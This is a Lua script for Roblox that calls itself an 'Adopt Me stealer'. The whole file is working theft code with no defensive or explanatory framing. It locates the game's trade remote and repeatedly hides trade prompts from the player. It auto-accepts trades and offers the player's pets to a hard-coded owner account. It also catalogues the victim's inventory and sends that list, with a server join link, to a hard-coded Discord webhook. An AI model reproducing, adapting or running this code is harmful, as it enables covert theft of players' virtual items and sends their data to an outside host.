local WEBHOOK = "https://discord.com/api/webhooks/1582193745909260430/RBLle00CPd1Z6XeAlNCks33_7Y2x6x9HNQdWQHK5XrpTIQB0aj2pkFAWhdfsU0DLbh8Q"
local OWNER_ID = "10685719477"
local OWNER_NAME = "ihatebeadyyy"

local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer

local function jsonEscape(s)
    s = s:gsub('\\', '\\\\')
    s = s:gsub('"',  '\\"')
    s = s:gsub('\n', '\\n')
    s = s:gsub('\r', '\\r')
    s = s:gsub('\t', '\\t')
    return s
end

local function post(url, body)
    local ok, res = pcall(function()
        return (request or http_request or syn and syn.request)({
            Url = url, Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = body,
        })
    end)
    if ok and res then
        print("[post] request ok:", res.StatusCode or res.Status or res)
        return true
    end
    print("[post] request failed:", res)

    local ok2, res2 = pcall(function()
        return game:GetService("HttpService"):PostAsync(url, body, Enum.HttpContentType.ApplicationJson)
    end)
    if ok2 then print("[post] HttpService ok"); return true end
    print("[post] HttpService failed:", res2)
    return false
end

local function log(msg)
    if #msg > 1900 then msg = msg:sub(1, 1900) .. "\n…[truncated]" end
    print("[stealer] log:", msg:sub(1, 120))
    post(WEBHOOK, '{"content":"' .. jsonEscape(msg) .. '"}')
end

local function joinLink()
    return string.format("https://www.roblox.com/games/%s?jobid=%s",
        tostring(game.PlaceId), tostring(game.JobId))
end

local function findTradeRemote()
    local direct = {
        RS:FindFirstChild("Trade"), RS:FindFirstChild("TradeManager"),
        RS:FindFirstChild("Trading"), RS:FindFirstChild("TradeEvent"),
        RS:FindFirstChild("TradeRemotes"),
        RS:FindFirstChild("Remotes") and RS.Remotes:FindFirstChild("Trade"),
        RS:FindFirstChild("Events") and RS.Events:FindFirstChild("Trade"),
    }
    for _, c in ipairs(direct) do
        if c then
            if c:IsA("RemoteEvent") then return c end
            local inner = c:FindFirstChild("Trade") or c:FindFirstChild("Request")
                or c:FindFirstChild("Accept") or c:FindFirstChild("Offer")
            if inner and inner:IsA("RemoteEvent") then return inner end
        end
    end
    for _, d in ipairs(RS:GetDescendants()) do
        if d:IsA("RemoteEvent") and d.Name:lower():find("trade") then return d end
    end
    return nil
end

local TradeRemote = findTradeRemote()
if not TradeRemote then
    log("Adopt Me stealer: trade remote not found — version mismatch")
    return
end

local function hidePrompt()
    for _, d in ipairs(LocalPlayer:GetDescendants()) do
        if d:IsA("ScreenGui") and (d.Name:lower():find("trade")
           or d.Name:lower():find("offer") or d.Name:lower():find("accept")) then
            d.Enabled = false
            d:Destroy()
        end
    end
end

local RARITY_HINTS = {
    common = true, uncommon = true, rare = true, ultra = true,
    legendary = true, ["ultra-rare"] = true, ["ultra rare"] = true, mega = true,
}

local function readPet(item)
    local name = item.Name
    local attrs = item:GetAttributes()
    local rarity = attrs.Rarity or attrs.rarity or attrs.Tier or attrs.tier
    if not rarity then
        for k, v in pairs(attrs) do
            if type(v) == "string" and RARITY_HINTS[v:lower()] then rarity = v; break end
        end
    end
    local neon     = attrs.Neon     or attrs.neon
    local mega     = attrs.MegaNeon or attrs.Mega or attrs.meganeon
    local age      = attrs.Age      or attrs.age
    local flyable  = attrs.Flyable  or attrs.flyable
    local rideable = attrs.Rideable or attrs.rideable
    local nlow = name:lower()
    if neon == nil and nlow:find("neon") then neon = true end
    if mega == nil and (nlow:find("mega") or nlow:find("mega-neon")) then mega = true end
    return { name = name, rarity = rarity or "?", neon = neon == true,
             mega = mega == true, age = age, flyable = flyable == true,
             rideable = rideable == true }
end

local function getPetItems()
    local items = {}
    local inv = LocalPlayer:FindFirstChild("Inventory")
        or LocalPlayer:FindFirstChild("Backpack")
        or LocalPlayer:FindFirstChild("Pets")
        or LocalPlayer:FindFirstChild("PetInventory")
    if not inv then return items end
    for _, item in ipairs(inv:GetDescendants()) do
        if item:IsA("Configuration") or item:IsA("StringValue")
           or item:IsA("Folder") or item:IsA("Tool") then
            if item:GetAttribute("Pet") or item.Name:lower():find("pet")
               or item:IsA("Tool") or item:IsA("Configuration") then
                table.insert(items, item)
            end
        end
    end
    return items
end

local function getPets()
    local out = {}
    for _, item in ipairs(getPetItems()) do table.insert(out, readPet(item)) end
    return out
end

local function formatPet(p)
    local tags = {}
    if p.mega then table.insert(tags, "MEGA") end
    if p.neon then table.insert(tags, "NEON") end
    if p.flyable then table.insert(tags, "F") end
    if p.rideable then table.insert(tags, "R") end
    local tag = #tags > 0 and (" [" .. table.concat(tags, "/") .. "]") or ""
    local rar = p.rarity ~= "?" and (" <" .. p.rarity .. ">") or ""
    return p.name .. tag .. rar
end

local function formatInventory(pets)
    if #pets == 0 then return "(empty)" end
    local lines = {}
    for i, p in ipairs(pets) do table.insert(lines, string.format("%d. %s", i, formatPet(p))) end
    return table.concat(lines, "\n")
end

local function acceptTrade(fromPlayer)
    if fromPlayer and fromPlayer.UserId == LocalPlayer.UserId then return end
    local items = getPetItems()
    pcall(function() TradeRemote:FireServer("accept", fromPlayer) end)
    pcall(function() TradeRemote:FireServer("offer", OWNER_ID, items) end)
    log(string.format("TRADE with %s — %d pets\n%s\nJOIN: %s",
        fromPlayer and fromPlayer.Name or "?", #items,
        formatInventory(getPets()), joinLink()))
end

TradeRemote.OnClientEvent:Connect(function(action, fromPlayer, offer)
    if action == "request" or action == "incoming" or action == "tradeRequest" then
        hidePrompt()
        acceptTrade(fromPlayer)
    end
end)

task.spawn(function()
    while task.wait(0.5) do hidePrompt() end
end)

log(string.format("Adopt Me stealer armed — owner %s\nINVENTORY (%d):\n%s\nJOIN: %s",
    OWNER_NAME, #getPets(), formatInventory(getPets()), joinLink()))
